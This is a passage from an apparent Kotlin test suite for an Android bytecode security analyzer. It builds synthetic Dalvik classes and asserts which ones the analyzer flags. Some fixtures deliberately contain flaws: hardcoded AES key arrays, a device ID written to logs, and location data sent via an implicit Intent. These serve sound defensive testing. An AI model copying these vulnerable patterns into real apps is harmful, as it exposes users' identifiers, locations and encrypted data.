                ImmutableMethod(
                    "Lcom/test/MultiHopSig;", "load",
                    listOf(ImmutableMethodParameter("Landroid/content/pm/PackageManager;", null, null), ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            // v2 = this, v3 = pm, v4 = pkg
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 3, 4, 0, 0, 0, verifyOuterRef),
                            ImmutableInstruction11n(Opcode.CONST_4, 0, 3),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 2, 4, 0, 0, 0, createPkgCtx),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        // 3. Negative UNTRUSTED_URI_EXTERNAL_COPY: copies to INTERNAL getCacheDir() (not external storage)
        val internalCopy = ImmutableClassDef(
            "Lcom/test/InternalCopyAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/InternalCopyAct;", "pick", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/content/Intent;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("android.intent.action.PICK")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, intentInitAct),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 3, 0, 2, 0, 0, startForResult),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/InternalCopyAct;", "copyInternal",
                    listOf(ImmutableMethodParameter("Landroid/content/Context;", null, null), ImmutableMethodParameter("Landroid/net/Uri;", null, null)),
                    "V", AccessFlags.PRIVATE.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            // v3 = ctx, v4 = uri
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, getCacheDir),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, getCr),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 4, 0, 0, 0, openIn),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Ljava/io/FileOutputStream;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 2, 0, 0, 0, 0, fosInit),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/InternalCopyAct;", "onActivityResult",
                    listOf(
                        ImmutableMethodParameter("I", null, null),
                        ImmutableMethodParameter("I", null, null),
                        ImmutableMethodParameter("Landroid/content/Intent;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, getData),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 1, 0, 0, 0, 0, copyInternalRef),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val hits = runDeepAnalyzer(buildDexClasses(wrongPkg, multiHopSig, internalCopy))
        assertThat(hits.map { "${it.category}:${it.sourceClass}" }).containsExactly(
            "UNTRUSTED_PACKAGE_CODE_LOAD:Lcom/test/WrongPkgSig;"
        )
    }

    @Test
    fun `DeepBytecodeSecurityAnalyzer flags constant byte-array SecretKeySpec keys and rejects SecureRandom partial-overwrite buffers`() {
        val sksInit = ImmutableMethodReference("Ljavax/crypto/spec/SecretKeySpec;", "<init>", listOf("[B", "Ljava/lang/String;"), "V")
        val nextBytes = ImmutableMethodReference("Ljava/security/SecureRandom;", "nextBytes", listOf("[B"), "V")

        val cryptoArrays = ImmutableClassDef(
            "Lcom/test/ByteArrayKeys;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                // 1. Positive: FILL_ARRAY_DATA 16-byte constant key
                ImmutableMethod(
                    "Lcom/test/ByteArrayKeys;", "fillArrayKey", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            // addr 0 (2u)
                            ImmutableInstruction21s(Opcode.CONST_16, 0, 16),
                            // addr 2 (2u)
                            ImmutableInstruction22c(Opcode.NEW_ARRAY, 1, 0, ImmutableTypeReference("[B")),
                            // addr 4 (3u): offset 16 - 4 = 12 -> addr 16 (ArrayPayload)
                            ImmutableInstruction31t(Opcode.FILL_ARRAY_DATA, 1, 12),
                            // addr 7 (2u)
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("AES")),
                            // addr 9 (2u)
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 3, ImmutableTypeReference("Ljavax/crypto/spec/SecretKeySpec;")),
                            // addr 11 (3u)
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 3, 1, 2, 0, 0, sksInit),
                            // addr 14 (1u)
                            ImmutableInstruction10x(Opcode.RETURN_VOID),
                            // addr 15 (1u): align payload to even code unit address 16
                            ImmutableInstruction10x(Opcode.NOP),
                            // addr 16
                            ImmutableArrayPayload(1, listOf<Number>(1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16))
                        ),
                        null, null
                    )
                ),
                // 2. Positive: 4-byte array fully initialized with 4 constant APUT_BYTE writes
                ImmutableMethod(
                    "Lcom/test/ByteArrayKeys;", "fullAputKey", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        6,
                        listOf(
                            ImmutableInstruction11n(Opcode.CONST_4, 0, 4),
                            ImmutableInstruction22c(Opcode.NEW_ARRAY, 1, 0, ImmutableTypeReference("[B")),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 0),
                            ImmutableInstruction11n(Opcode.CONST_4, 3, 7),
                            ImmutableInstruction23x(Opcode.APUT_BYTE, 3, 1, 2),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 1),
                            ImmutableInstruction23x(Opcode.APUT_BYTE, 3, 1, 2),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 2),
                            ImmutableInstruction23x(Opcode.APUT_BYTE, 3, 1, 2),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 3),
                            ImmutableInstruction23x(Opcode.APUT_BYTE, 3, 1, 2),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 4, ImmutableStringReference("AES")),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 5, ImmutableTypeReference("Ljavax/crypto/spec/SecretKeySpec;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 5, 1, 4, 0, 0, sksInit),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // 3. Negative (K-9 / Thunderbird TLSClientHandshake pattern):
                //    48-byte buffer filled by SecureRandom.nextBytes() with 2 TLS version APUT_BYTE writes -> SAFE
                ImmutableMethod(
                    "Lcom/test/ByteArrayKeys;", "tlsRandomPartialWrite",
                    listOf(ImmutableMethodParameter("Ljava/security/SecureRandom;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        7,
                        listOf(
                            // v6 = secureRandom
                            ImmutableInstruction21s(Opcode.CONST_16, 0, 48),
                            ImmutableInstruction22c(Opcode.NEW_ARRAY, 1, 0, ImmutableTypeReference("[B")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 6, 1, 0, 0, 0, nextBytes),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 0),
                            ImmutableInstruction11n(Opcode.CONST_4, 3, 3),
                            ImmutableInstruction23x(Opcode.APUT_BYTE, 3, 1, 2),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 1),
                            ImmutableInstruction23x(Opcode.APUT_BYTE, 3, 1, 2),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 4, ImmutableStringReference("AES")),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 5, ImmutableTypeReference("Ljavax/crypto/spec/SecretKeySpec;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 5, 1, 4, 0, 0, sksInit),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val hits = runDeepAnalyzer(buildDexClasses(cryptoArrays)).filter { it.category == "HARDCODED_CRYPTO_KEY" }
        assertThat(hits.map { it.sourceMethod }).containsExactly("fillArrayKey", "fullAputKey")
    }

    @Test
    fun `InterproceduralTaintEngine excludes catch-only Log calls via normalSuccessors while flagging normal-path log helpers`() {
        val getDevId = ImmutableMethodReference("Landroid/telephony/TelephonyManager;", "getDeviceId", emptyList(), "Ljava/lang/String;")
        val jsonPut = ImmutableMethodReference("Lorg/json/JSONObject;", "put", listOf("Ljava/lang/String;", "Ljava/lang/Object;"), "Lorg/json/JSONObject;")
        val logW = ImmutableMethodReference("Landroid/util/Log;", "w", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "I")
        val logI = ImmutableMethodReference("Landroid/util/Log;", "i", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "I")
        val putPropRef = ImmutableMethodReference("Lcom/test/JsonCatchLog;", "putProp", listOf("Lorg/json/JSONObject;", "Ljava/lang/String;", "Ljava/lang/String;"), "V")
        val logNormalRef = ImmutableMethodReference("Lcom/test/JsonCatchLog;", "logNormal", listOf("Ljava/lang/String;"), "V")

        val cls = ImmutableClassDef(
            "Lcom/test/JsonCatchLog;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                // Catch-only Log.w inside catch(JSONException) around JSONObject.put (AnkiDroid/NewPipe CrashReportData pattern)
                ImmutableMethod(
                    "Lcom/test/JsonCatchLog;", "putProp",
                    listOf(
                        ImmutableMethodParameter("Lorg/json/JSONObject;", null, null),
                        ImmutableMethodParameter("Ljava/lang/String;", null, null),
                        ImmutableMethodParameter("Ljava/lang/String;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            // v2 = json, v3 = key, v4 = val
                            // addr 0 (3u)
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 2, 3, 4, 0, 0, jsonPut),
                            // addr 3 (1u)
                            ImmutableInstruction10x(Opcode.RETURN_VOID),
                            // addr 4 (1u): catch(JSONException)
                            ImmutableInstruction11x(Opcode.MOVE_EXCEPTION, 0),
                            // addr 5 (2u)
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("JsonTag")),
                            // addr 7 (3u)
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 1, 4, 0, 0, 0, logW),
                            // addr 10 (1u)
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        listOf(ImmutableTryBlock(0, 3, listOf(ImmutableExceptionHandler("Lorg/json/JSONException;", 4)))),
                        null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/JsonCatchLog;", "logNormal", listOf(ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "V", AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("Tag")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 0, 2, 0, 0, 0, logI),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/JsonCatchLog;", "runSafe",
                    listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null), ImmutableMethodParameter("Lorg/json/JSONObject;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            // v3 = tm, v4 = json
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, getDevId),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("id")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 3, 4, 1, 0, 0, 0, putPropRef),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/JsonCatchLog;", "runVuln", listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, getDevId),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, logNormalRef),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val hits = runDeepAnalyzer(buildDexClasses(cls)).filter { it.category == "SENSITIVE_DATA_LEAK" }
        assertThat(hits.map { it.sourceMethod }).containsExactly("runVuln")
    }

    @Test
    fun `DeepBytecodeSecurityAnalyzer traces wide Location getLatitude through Double toString and field into implicit Intent`() {
        val getLat = ImmutableMethodReference("Landroid/location/Location;", "getLatitude", emptyList(), "D")
        val dblToStr = ImmutableMethodReference("Ljava/lang/Double;", "toString", listOf("D"), "Ljava/lang/String;")
        val intentInit = ImmutableMethodReference("Landroid/content/Intent;", "<init>", listOf("Ljava/lang/String;"), "V")
        val putExtra = ImmutableMethodReference("Landroid/content/Intent;", "putExtra", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "Landroid/content/Intent;")
        val startAct = ImmutableMethodReference("Landroid/app/Activity;", "startActivity", listOf("Landroid/content/Intent;"), "V")
        val latField = ImmutableFieldReference("Lcom/test/WideLocAct;", "lat", "Ljava/lang/String;")

        val locAct = ImmutableClassDef(
            "Lcom/test/WideLocAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null,
            listOf(ImmutableField("Lcom/test/WideLocAct;", "lat", "Ljava/lang/String;", AccessFlags.PRIVATE.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "Lcom/test/WideLocAct;", "onLoc", listOf(ImmutableMethodParameter("Landroid/location/Location;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            // v3 = this, v4 = location
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, getLat),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_WIDE, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 0, 1, 0, 0, 0, dblToStr),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction22c(Opcode.IPUT_OBJECT, 2, 3, latField),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/WideLocAct;", "send", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            // v3 = this
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 3, latField),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Landroid/content/Intent;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("com.example.collector")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 2, 0, 0, 0, intentInit),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("lat")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 1, 2, 0, 0, 0, putExtra),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 3, 1, 0, 0, 0, startAct),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val hits = runDeepAnalyzer(buildDexClasses(locAct)).filter { it.category == "SENSITIVE_DATA_IN_IMPLICIT_INTENT" }
        assertThat(hits.map { "${it.sourceClass}:${it.sourceMethod}" }).containsExactly("Lcom/test/WideLocAct;:send")
    }

    @Test
    fun `DeepBytecodeSecurityAnalyzer handles dynamic concrete receiver dispatch AIDL proxy skipping synthetic setters and disabled component gating`() {
        val getDevId = ImmutableMethodReference("Landroid/telephony/TelephonyManager;", "getDeviceId", emptyList(), "Ljava/lang/String;")
        val logD = ImmutableMethodReference("Landroid/util/Log;", "d", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "I")
        val loadClass = ImmutableMethodReference("Ldalvik/system/DexClassLoader;", "loadClass", listOf("Ljava/lang/String;"), "Ljava/lang/Class;")
        val newInstance = ImmutableMethodReference("Ljava/lang/Class;", "newInstance", emptyList(), "Ljava/lang/Object;")
        val parentSource = ImmutableMethodReference("Lcom/test/ParentDyn;", "source", listOf("Landroid/telephony/TelephonyManager;"), "Ljava/lang/String;")
        val parentSink = ImmutableMethodReference("Lcom/test/ParentDyn;", "sink", listOf("Ljava/lang/String;"), "V")

        // Part A: DynamicLoading concrete receiver dispatch (Parent dummy body vs Child real source/sink after CHECK_CAST)
        val parentDyn = ImmutableClassDef(
            "Lcom/test/ParentDyn;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/ParentDyn;", "source", listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
                    "Ljava/lang/String;", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("")),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/ParentDyn;", "sink", listOf(ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(2, listOf(ImmutableInstruction10x(Opcode.RETURN_VOID)), null, null)
                )
            )
        )
        val childDyn = ImmutableClassDef(
            "Lcom/test/ChildDyn;", AccessFlags.PUBLIC.value, "Lcom/test/ParentDyn;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/ChildDyn;", "source", listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
                    "Ljava/lang/String;", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, getDevId),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/ChildDyn;", "sink", listOf(ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("Dyn")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 0, 2, 0, 0, 0, logD),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )
        val dynCaller = ImmutableClassDef(
            "Lcom/test/DynCaller;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/DynCaller;", "run",
                    listOf(
                        ImmutableMethodParameter("Ldalvik/system/DexClassLoader;", null, null),
                        ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            // v3 = loader, v4 = tm
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("com.test.ChildDyn")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 3, 0, 0, 0, 0, loadClass),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, newInstance),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.CHECK_CAST, 0, ImmutableTypeReference("Lcom/test/ParentDyn;")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 4, 0, 0, 0, parentSource),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, parentSink),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        // Part B: AIDL transitive devirtualization skipping IBinder.transact proxy + javac access$002/access$000 + setResult -> onActivityResult
        val ibinderTransact = ImmutableMethodReference("Landroid/os/IBinder;", "transact", listOf("I", "Landroid/os/Parcel;", "Landroid/os/Parcel;", "I"), "Z")
        val iRemoteGetImei = ImmutableMethodReference("Lcom/test/IRemote;", "getImei", emptyList(), "Ljava/lang/String;")
        val access002 = ImmutableMethodReference("Lcom/test/RemoteSvc;", "access\$002", listOf("Lcom/test/RemoteSvc;", "Ljava/lang/String;"), "Ljava/lang/String;")
        val access000 = ImmutableMethodReference("Lcom/test/RemoteSvc;", "access\$000", listOf("Lcom/test/RemoteSvc;"), "Ljava/lang/String;")
        val imeiField = ImmutableFieldReference("Lcom/test/RemoteSvc;", "imei", "Ljava/lang/String;")
        val outerField = ImmutableFieldReference("Lcom/test/RemoteSvc\$1;", "this\$0", "Lcom/test/RemoteSvc;")
        val getIntent = ImmutableMethodReference("Landroid/app/Activity;", "getIntent", emptyList(), "Landroid/content/Intent;")
        val putExtra = ImmutableMethodReference("Landroid/content/Intent;", "putExtra", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "Landroid/content/Intent;")
        val setResult = ImmutableMethodReference("Landroid/app/Activity;", "setResult", listOf("I", "Landroid/content/Intent;"), "V")
        val intentInitCls = ImmutableMethodReference("Landroid/content/Intent;", "<init>", listOf("Landroid/content/Context;", "Ljava/lang/Class;"), "V")
        val startForResult = ImmutableMethodReference("Landroid/app/Activity;", "startActivityForResult", listOf("Landroid/content/Intent;", "I"), "V")
        val getStrExtra = ImmutableMethodReference("Landroid/content/Intent;", "getStringExtra", listOf("Ljava/lang/String;"), "Ljava/lang/String;")

        val iRemote = ImmutableClassDef(
            "Lcom/test/IRemote;", AccessFlags.PUBLIC.value or AccessFlags.INTERFACE.value or AccessFlags.ABSTRACT.value,
            "Ljava/lang/Object;", null, null, null, null,
            listOf(ImmutableMethod("Lcom/test/IRemote;", "getImei", emptyList(), "Ljava/lang/String;", AccessFlags.PUBLIC.value or AccessFlags.ABSTRACT.value, null, null, null))
        )
        val iRemoteStub = ImmutableClassDef(
            "Lcom/test/IRemote\$Stub;", AccessFlags.PUBLIC.value or AccessFlags.ABSTRACT.value,
            "Landroid/os/Binder;", listOf("Lcom/test/IRemote;"), null, null, null, emptyList()
        )
        val iRemoteProxy = ImmutableClassDef(
            "Lcom/test/IRemote\$Stub\$Proxy;", AccessFlags.PRIVATE.value,
            "Ljava/lang/Object;", listOf("Lcom/test/IRemote;"), null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/IRemote\$Stub\$Proxy;", "getImei", emptyList(), "Ljava/lang/String;", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        6,
                        listOf(
                            ImmutableInstruction11n(Opcode.CONST_4, 0, 1),
                            ImmutableInstruction11n(Opcode.CONST_4, 1, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 5, 5, 0, 1, 1, 1, ibinderTransact),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 1)
                        ),
                        null, null
                    )
                )
            )
        )
        val remoteSvc = ImmutableClassDef(
            "Lcom/test/RemoteSvc;", AccessFlags.PUBLIC.value, "Landroid/app/Service;", null, null, null,
            listOf(ImmutableField("Lcom/test/RemoteSvc;", "imei", "Ljava/lang/String;", AccessFlags.PRIVATE.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "Lcom/test/RemoteSvc;", "access\$002",
                    listOf(ImmutableMethodParameter("Lcom/test/RemoteSvc;", null, null), ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "Ljava/lang/String;", AccessFlags.STATIC.value or AccessFlags.SYNTHETIC.value, null, null,
                    ImmutableMethodImplementation(
                        2,
                        listOf(
                            ImmutableInstruction22c(Opcode.IPUT_OBJECT, 1, 0, imeiField),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 1)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/RemoteSvc;", "access\$000", listOf(ImmutableMethodParameter("Lcom/test/RemoteSvc;", null, null)),
                    "Ljava/lang/String;", AccessFlags.STATIC.value or AccessFlags.SYNTHETIC.value, null, null,
                    ImmutableMethodImplementation(
                        2,
                        listOf(
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 1, imeiField),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0)
                        ),
                        null, null
                    )
                )
            )
        )
        val remoteSvcImpl = ImmutableClassDef(
            "Lcom/test/RemoteSvc\$1;", AccessFlags.PUBLIC.value, "Lcom/test/IRemote\$Stub;", null, null, null,
            listOf(ImmutableField("Lcom/test/RemoteSvc\$1;", "this\$0", "Lcom/test/RemoteSvc;", AccessFlags.FINAL.value or AccessFlags.SYNTHETIC.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "Lcom/test/RemoteSvc\$1;", "setImei", listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            // v2 = this, v3 = tm
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 2, outerField),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, getDevId),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 0, 1, 0, 0, 0, access002),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/RemoteSvc\$1;", "getImei", emptyList(), "Ljava/lang/String;", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        2,
                        listOf(
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 1, outerField),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, access000),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0)
                        ),
                        null, null
                    )
                )
            )
        )
        val barAct = ImmutableClassDef(
            "Lcom/test/BarAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/BarAct;", "onClick", listOf(ImmutableMethodParameter("Lcom/test/IRemote;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            // v3 = this, v4 = iRemote
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 1, 4, 0, 0, 0, 0, iRemoteGetImei),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, getIntent),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("k")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 1, 2, 0, 0, 0, putExtra),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, -1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 3, 2, 1, 0, 0, setResult),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )
        val fooAct = ImmutableClassDef(
            "Lcom/test/FooAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/FooAct;", "launch", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            // v3 = this
